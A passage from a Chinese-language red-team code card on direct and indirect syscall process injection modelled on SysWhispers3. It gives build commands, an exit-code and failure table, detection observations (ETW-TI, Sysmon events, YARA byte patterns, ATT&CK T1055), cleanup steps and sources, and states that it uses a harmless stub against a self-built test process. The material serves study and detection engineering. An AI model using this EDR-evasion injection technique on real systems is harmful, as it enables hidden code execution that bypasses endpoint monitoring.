  检测/噪声：直接模式在自有 `.text` 产生 `4C 8B D1 B8`/`0F 05 C3` 序列与不在 ntdll 的 syscall 返回 RIP，InstrumentationCallback 与 ETW-TI 调用栈可见；间接模式跳过 `ntdll!Nt*` 入口 inline hook，但 ETW-TI、内核线程回调与 Sysmon 8/10 仍可能命中；本程序自产 `stderr` JSON Lines 属本机留痕，具体事件与字段见「对应检测观测」。
构建：`ml64 /nologo /c /Fo<OBJ_DIR>\sw3stubs.obj /DSSN_NTALLOCATEVIRTUALMEMORY=<SSN> /DSSN_NTWRITEVIRTUALMEMORY=<SSN> /DSSN_NTCREATETHREADEX=<SSN> sw3stubs.asm && cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS sw3card.cpp <OBJ_DIR>\sw3stubs.obj kernel32.lib /Fe:sw3card.exe`（MSVC 19.3x / VS 2022 x64 工具集含 ml64；Windows SDK 10.0.22621；三个 `<SSN>` 各自替换为经目标 build 核对的十进制或十六进制值且互不相同；NASM 语义等价，需 `default rel` 并用 `[rel SW3_GateAddress]`；仅存源码，不提交 `.obj`/`.exe`）。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不打开进程 | 0 | `E_OK` |
| `--selftest` 通过 | 完成四层配置合并、SSN 哨兵与范围校验、桩文件读取、间接模式三个 gate 只读解析；不发起任何 syscall | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 直接模式正常注入 | 依次执行 3 个直接桩；`NtAllocateVirtualMemory`→`NtWriteVirtualMemory`→`NtCreateThreadEx` 均返回 `STATUS_SUCCESS`，远线程以退出码 0 结束，释放远程页并关句柄 | 0 | `E_OK`（`alloc.ok`/`write.ok`/`thread.created`/`thread.exited`/`cleanup.freed`） |
| 间接模式正常注入 | C++ 解析三个目标桩 `0F 05 C3` 地址并逐个写入 `SW3_GateAddress`；`syscall` 的 RIP 与返回 RIP 落在 ntdll，其余同上 | 0 | `E_OK`（含 `gate.resolved`） |
| `<SSN>` 未注入、为 0 或超出 `0x1000`，或三值重复 | 启动即拒绝，不读桩、不打开进程 | 3 | `E_VERIFY`（`ssn.reject`） |
| 间接模式找不到 `0F 05 C3`、`ntdll` 不在 System32 或页非 `MEM_IMAGE` | 记 `gate.reject`，不回退到直接 syscall，不打开进程 | 3 | `E_VERIFY` |
| `--pid` 为 0、4、当前进程，或 `--wait-ms`/`--mode`/`--log-level` 非法 | 参数护栏拒绝 | 1 | `E_ARG` |
| 显式 `--config` 或 `CSKF_CONFIG` 不存在/不可读 | 不继续合并，退出 1 | 1 | `E_ARG` |
| JSON 语法错误、BOM、非 UTF-8、重复键、嵌套对象/数组、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |
| JSON 字段类型不符、环境变量数字解析失败 | 校验失败 | 3 | `E_VERIFY` |
| 未知 JSON 字段 | 忽略并只记一次计数告警，不打印字段名与值 | 0（正常继续） | `config.unknown` |
| `OpenProcess` 返回 `ERROR_ACCESS_DENIED` | 不分配内存，直接退出 | 4 | `E_PERM`（`openprocess.fail`） |
| `OpenProcess` 其他失败、`IsWow64Process2` 失败 | 记 Win32 错误码后退出 | 2 | `E_INTERNAL` |
| 系统关键映像名或 `PS_PROTECTION.Type != 0`（PPL/受保护） | 拒绝目标并关句柄 | 3 | `E_VERIFY`（`target.reject`） |
| 注入端或目标非原生 AMD64（含 WOW64） | 打开后、分配前拒绝 | 3 | `E_VERIFY`（`arch.fail`） |
| 任一原生调用返回 `STATUS_ACCESS_DENIED`（含 ACG/CIG 阻止 RWX） | 停止后续调用；已分配时尝试释放 | 4 | `E_PERM` |
| 任一原生调用返回 `STATUS_INVALID_PARAMETER`/`STATUS_INVALID_HANDLE`/`STATUS_PARTIAL_COPY`/`STATUS_INVALID_PAGE_PROTECTION` | 程序拒绝把负 NTSTATUS 写成 0；已分配时尝试释放 | 3 | `E_VERIFY` |
| 任一原生调用返回 `STATUS_NO_MEMORY`/`STATUS_CONFLICTING_ADDRESSES`/`STATUS_PROCESS_IS_TERMINATING` 等 | 归入内部错误；已分配时尝试释放 | 2 | `E_INTERNAL` |
| `NtWriteVirtualMemory` 返回成功但 `written != payload.size()` | 判短写失败，不创建线程 | 3 | `E_VERIFY`（`write.fail`） |
| `WaitForSingleObject` 超时或失败 | 退出 2，不强制终止远线程、不释放仍可能执行的远程页，由停止自建测试进程兜底 | 2 | `E_TIMEOUT`（`thread.timeout`） |
| 远线程退出码非 0（如 `0xC0000005`） | 记 `thread.exit_abnormal`，确认已退出后释放远程页 | 3 | `E_VERIFY` |
| 低于 `<LOG_LEVEL>` 的事件 | 不写 `stderr`，流程与退出码不变 | — | — |

## 对应检测观测

以下观测点依据库内 [直接与间接系统调用：检测映射](../../../../终端检测机制深挖/直接与间接系统调用/检测映射.md)、[机制与源码拆解](../../../../终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md) 第 5 节、[用户态钩子与解除：检测映射](../../../../终端检测机制深挖/用户态钩子与解除/检测映射.md)、[内核回调与驱动检测：检测映射](../../../../终端检测机制深挖/内核回调与驱动检测/检测映射.md) 与 [遥测覆盖与盲区：机制与源码拆解](../../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md) 整理；本卡只做文档核对，未在实机采集事件，事件号、字段名与阈值落地前须按目标 Windows/Sysmon 版本核对，规则命中与误报阈值**写卡时回填**。

- **调用栈缺少 ntdll 返回帧 / 返回 RIP 异常**：内核 ETW-TI 或 EDR stackwalk 带用户态现场（RIP、RSP、`[rsp]`、栈回溯、`eax`）时，直接模式的 `syscall` RIP 与内核返回 RIP 均在本模块 `.text`，InstrumentationCallback 记录的返回 RIP 不在 ntdll 桩内；间接模式的 RIP 与返回 RIP 落在 ntdll，但应继续核对 `[rsp]` 指向的调用点前一条是否是 `call ntdll!Nt*`，以及 `SW3_GateAddress` 所在桩的 `mov eax, imm` 是否等于当前 `eax`（本卡取目标桩自身，两者一致）。注意**正常调用 ntdll 时栈上也没有 ntdll 栈帧**（ntdll 桩无 `push rbp`/`sub rsp`），因此「缺少 ntdll 帧」只能作辅助线索，不能单点判定；须联合 RIP 所属模块与调用点反汇编，判据见 [检测映射](../../../../终端检测机制深挖/直接与间接系统调用/检测映射.md) 第 3 节。对应 Sigma/YARA 规则名**写卡时回填**。
- **`syscall` 指令来自非 ntdll 内存**：内存扫描或 YARA 检查非 `ntdll.dll`/`wow64cpu.dll` 模块 `.text` 与 `MEM_PRIVATE` 可执行区中的 `0F 05 C3`、`4C 8B D1 B8 ?? ?? 00 00 0F 05 C3` 及 `mov r11, [rip+...]; jmp r11` 形态；按模块路径、签名、是否 `MEM_IMAGE` 过滤，扫描需在载荷解码后进行。误报来源包括调试器、仿真器、加密狗 SDK 与安全产品自带桩，合法签名模块内嵌桩尤其难以仅凭字节区分。库内方向见 [检测映射](../../../../终端检测机制深挖/直接与间接系统调用/检测映射.md) 第 4 节与 [用户态钩子与解除：检测映射](../../../../终端检测机制深挖/用户态钩子与解除/检测映射.md) 第 4 节；具体规则名与阈值**写卡时回填**。
- **用户态钩子与 EDR 遥测缺失（钩子/内核差集）**：若 EDR 只在 `ntdll!Nt*` 入口下 inline hook，直接模式与间接模式都会使该 API 的用户态事件与参数级拦截消失，而 `NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtCreateThreadEx` 在内核侧仍执行。检测侧可对比「用户态 hook 计数」与「内核事件计数」的差集；不要把「无用户态钩子事件」或「无告警」判为无害。若 EDR 覆盖到 `syscall; ret` 字节本身，本卡的 `resolve_gate` 校验会失败（退出 3），间接模式不静默降级。InstrumentationCallback 的跨版本行为与注销对抗见 [机制与源码拆解](../../../../终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md) 第 5.1 节。
- **ETW-TI 与内核线程/对象回调**：`Microsoft-Windows-Threat-Intelligence`（GUID `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）由内核在敏感服务分派处发出，覆盖内存分配/写入/保护、进程与线程打开、线程创建等，Task 1–10、Keyword 位区分 LOCAL/REMOTE 与调用者类型，附带 PID/TID 及（开启 stackwalk 时）用户栈；消费通常要求反恶意软件签名、ELAM 与 `PS_PROTECTED_ANTIMALWARE_LIGHT` 准入，普通 Sysmon/ETW 会话收不到，见 [内核回调与驱动检测：检测映射](../../../../终端检测机制深挖/内核回调与驱动检测/检测映射.md) 第 2.4 节与 [遥测覆盖与盲区：机制与源码拆解](../../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)。内核线程回调与 `Microsoft-Windows-Kernel-Process` 不受用户态路径影响；具体 Task/Keyword 与事件 ID 依 Windows 版本核对，本库未实测，**写卡时回填**。
- **Sysmon 与 Windows 安全日志**：EID 10 `ProcessAccess` 看 `SourceImage`、`TargetImage`、`GrantedAccess`（本卡 `0x43A`，含 `0x0008` `PROCESS_VM_OPERATION`、`0x0020` `PROCESS_VM_WRITE`、`0x0002` `PROCESS_CREATE_THREAD`）与 `CallTrace`（格式随版本变化）；EID 8 `CreateRemoteThread` 看 `SourceImage`、`TargetImage`、`StartAddress`、`StartModule`、`StartFunction`（`StartModule` 为空或 `StartAddress` 落在私有内存时可疑）；EID 1 `ProcessCreate` 看 `Image`、`CommandLine`、`ParentImage`、`Hashes`；EID 7 `ImageLoad` 看 `ImageLoaded`、`Signed`、`Signature`、`SignatureStatus`。Sysmon 没有通用 `NtWriteVirtualMemory`/`NtAllocateVirtualMemory` 事件，也没有调用栈全量字段；EID 8 对原生 `NtCreateThreadEx` 是否命中取决于 Sysmon 版本与驱动关联条件，缺失不能当作无注入证据。Windows 安全日志 4688（需开进程创建审核与命令行记录）、4689 用于进程来源关联。字段与采集边界见 [Sysmon 日志采集 README](../../../../Sysmon日志采集/README.md) 与 [进程注入家族：检测映射](../../../../内存与执行环境/进程注入家族/检测映射.md)；对应的本卡 Sigma 规则名与阈值**写卡时回填**。
- **ATT&CK 回填**：`T1055`（Process Injection，[官方页](https://attack.mitre.org/techniques/T1055/)，Windows，战术 Defense Evasion/TA0005 与 Privilege Escalation/TA0004）对应「向自建测试进程分配、写入并创建远程线程」这一类行为；`T1620`（Reflective Code Loading，[官方页](https://attack.mitre.org/techniques/T1620/)，Windows，Defense Evasion/TA0005）只在载荷自行反射加载时相关，本卡的无害 `31 C0 C3` 桩不触发反射加载，不应直接当作本卡主映射。库内系统调用专属检测规则映射条目**写卡时回填**。

## 清理与回滚

- 程序内清理：远线程在超时前结束且退出码为 0 时调用 `VirtualFreeEx(hProc, base, 0, MEM_RELEASE)` 释放远程页并 `CloseHandle` 关闭线程与进程句柄；`VirtualFreeEx` 失败记 WARN `cleanup.skip`。等待超时时保留远程页不释放，避免释放正在执行的内存，关闭线程与进程句柄后退出 2，由停止自建测试进程或恢复虚拟机快照兜底。本卡不改 `ntdll`、不写注册表、不建服务，没有需要还原的系统内存或配置。
- 删除测试产物：删除编译产生的 `sw3card.exe`、`sw3stubs.obj`、`sw3card.obj`，临时 `cskf.json`、重定向的 `stderr` 日志与自备测试桩文件；核对仓库中只保留本卡 Markdown，无二进制、日志和临时配置残留在提交范围。
- 进程与虚拟机：仅对已确认的自建测试进程执行 `Stop-Process -Id <TARGET_PID> -Force`，或关闭隔离测试虚拟机并恢复测试前快照；若远线程异常导致目标进程状态不可预期，优先恢复快照，不手工改写系统 DLL 或内核结构。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_TARGET_PID`、`CSKF_SHELLCODE_FILE`、`CSKF_LOG_LEVEL`、`CSKF_WAIT_MS`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_WAIT_MS`）；若为对照观测临时启用 Sysmon 或 ETW-TI 采集，用备份配置恢复并删除采集到的 evtx 副本；复验 `Get-ChildItem Env:CSKF_*` 为空、采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、构建/校验与收尾四节格式及写入边界。
- [写作规范](../../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层注入、JSON Lines 日志字段、退出码 0–4、错误短码与依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../../RED-C2X-HANDOFF.md)：R-C2X-33 清单行与交付约定。
- [免杀与终端规避代码卡 README](../../README.md)：`规避/syscall/` 子目录用途与 R-C2X-33 行（本次交付按限制只写卡文件，未改 README 与交接表）。
- [直接与间接系统调用：机制与源码拆解](../../../../终端检测机制深挖/直接与间接系统调用/机制与源码拆解.md)、[检测映射](../../../../终端检测机制深挖/直接与间接系统调用/检测映射.md)、[专题 README](../../../../终端检测机制深挖/直接与间接系统调用/README.md)：x64 调用约定与栈布局、SSN 版本漂移表、四种恢复方式、调用现场判据、观测层次与盲区。
- [SysWhispers3 关键代码注释](../../../../终端检测机制深挖/直接与间接系统调用/拆解注释/SysWhispers3-恢复方式与SC_Address注释.md)、[SysWhispers3 README](../../../../终端检测机制深挖/直接与间接系统调用/上游原文/SysWhispers3/README.md)、[生成桩示例](../../../../终端检测机制深挖/直接与间接系统调用/上游原文/SysWhispers3/example-output/Syscalls-asm.x64.asm)、[生成器源码](../../../../终端检测机制深挖/直接与间接系统调用/上游原文/SysWhispers3/syswhispers.py)：恢复方式、生成桩形态与 `SC_Address` 邻居扫描；本卡只引用与对照，不复制原文。
- [来源说明：直接与间接系统调用](../../../../../参考资料/来源说明/红队与对抗/直接与间接系统调用.md)：上游固定提交、许可依据、SHA-256 校验与未执行声明。
- [用户态钩子与解除：检测映射](../../../../终端检测机制深挖/用户态钩子与解除/检测映射.md)、[内核回调与驱动检测：检测映射](../../../../终端检测机制深挖/内核回调与驱动检测/检测映射.md)、[进程注入家族：检测映射](../../../../内存与执行环境/进程注入家族/检测映射.md)、[遥测覆盖与盲区：机制与源码拆解](../../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)、[Sysmon 日志采集 README](../../../../Sysmon日志采集/README.md)：inline hook、ETW-TI 准入、内核回调与 Sysmon 事件字段。
- [NtCreateThreadEx 与 RtlCreateUserThread 远程线程](../../注入/NtCreateThreadEx与RtlCreateUserThread.md)：三条原生调用的参数布局、NTSTATUS 判读与 x64 11 参数易错点对照。

### 官方文档与上游出处（取得日期 2026-12-22）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| SysWhispers3（README、`syswhispers.py`、`example-output/Syscalls-asm.x64.asm`） | @klezVirus | <https://github.com/klezVirus/SysWhispers3> | commit `31cfc93c9466b52ae79d60925b0b5e0a1f653b88`（库内归档取得 2026-12-20，本卡核对 2026-12-22） | Apache-2.0（仅链接引用与机制核对，不复制源码、不合并再分发） |
| SysWhispers2（地址排序求 SSN 机制对照） | Jackson T.（@Jackson_T）、@modexpblog | <https://github.com/jthuraisamy/SysWhispers2> | commit `05ad0d9ec769fac2776c992d2cb55b09bd604f9a` | Apache-2.0（仅链接引用） |
| Windows SDK Downloads / MSVC 与 ml64 工具集 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x / VS 2022 x64 工具集（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| VirtualAllocEx / CreateRemoteThread（Win32 对照入口与内存保护、句柄权限常量） | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualallocex> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createremotethread> | Windows SDK 10.0.22621 | 文档 CC BY 4.0 |
| MITRE ATT&CK：T1055 Process Injection；T1620 Reflective Code Loading | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1620/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本文与所附 C++17、MASM x64 源码为项目原创内容，采用 MIT 许可（项目补写）。SysWhispers3 与 SysWhispers2 上游源码为 Apache-2.0，本卡仅以库内相对链接引用、不复制其生成器或 `base.c` 原文、不构成再授权；文中引用的 Microsoft 产品名称、API 名称、事件编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。文中不包含真实 C2 地址、令牌、凭据、密钥、真实 SSN 表或恶意载荷；示例时间戳、PID、RVA、SSN 宏写法与日志均为虚构或占位。

取得日期：2026-12-22。
